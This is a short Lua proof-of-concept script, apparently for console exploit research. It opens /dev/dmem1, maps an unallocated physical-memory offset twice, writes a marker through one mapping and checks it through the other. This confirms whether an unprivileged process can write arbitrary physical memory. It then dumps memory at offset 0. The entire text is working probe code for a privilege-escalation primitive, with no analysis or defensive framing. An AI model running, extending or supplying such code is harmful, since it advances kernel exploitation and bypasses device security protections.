-- Does writing to an UNOWNED dmem offset persist to real backing store (not a private zero page)?
-- Map unowned offset twice (two VAs). Write marker via VA1. If VA2 reads it back => real shared phys
-- backing an offset we never allocated = unprivileged physical-DMEM WRITE. Also re-dump offset 0 wider.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local SIZE=0x4000
local BAD=num(uint64("0xffffffffffffffff"))
local fd
local function mapP(off) return uint64(syscall.mmap(0,SIZE,3,0x0E000001,fd,off)) end
local function valid(a) return num(a)~=BAD and num(a)>0 end

function main()
  p("[W] pid=%d", num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))

  -- write-persistence on an unowned offset
  local off = uint64("0x8000000")
  local A=mapP(off); local B=mapP(off)
  p("[W] unowned off=%s A=%s B=%s", hex(off), hex(A), hex(B))
  if valid(A) and valid(B) then
    local MK=uint64("0x00000000CAFEBABE")
    p("[W] A[+0x1000] before=%s", hex(memory.read_qword(A+0x1000)))
    memory.write_qword(A+0x1000, MK)
    local rb_a=memory.read_qword(A+0x1000)
    local rb_b=memory.read_qword(B+0x1000)
    p("[W] after write via A: A=%s B=%s  persists=%s shared_backing=%s",
      hex(rb_a), hex(rb_b), tostring(num(rb_a)==num(MK)), tostring(num(rb_b)==num(MK)))
  end

  -- re-dump offset 0 wider (the GPU-ish region)
  local Z=mapP(uint64(0))
  if valid(Z) then
    p("[W] offset0 dump:")
    for i=0,7 do p("[W]   +%#05x = %s", i*8, hex(memory.read_qword(Z+i*8))) end
  end
  p("[W] done")
end
main()
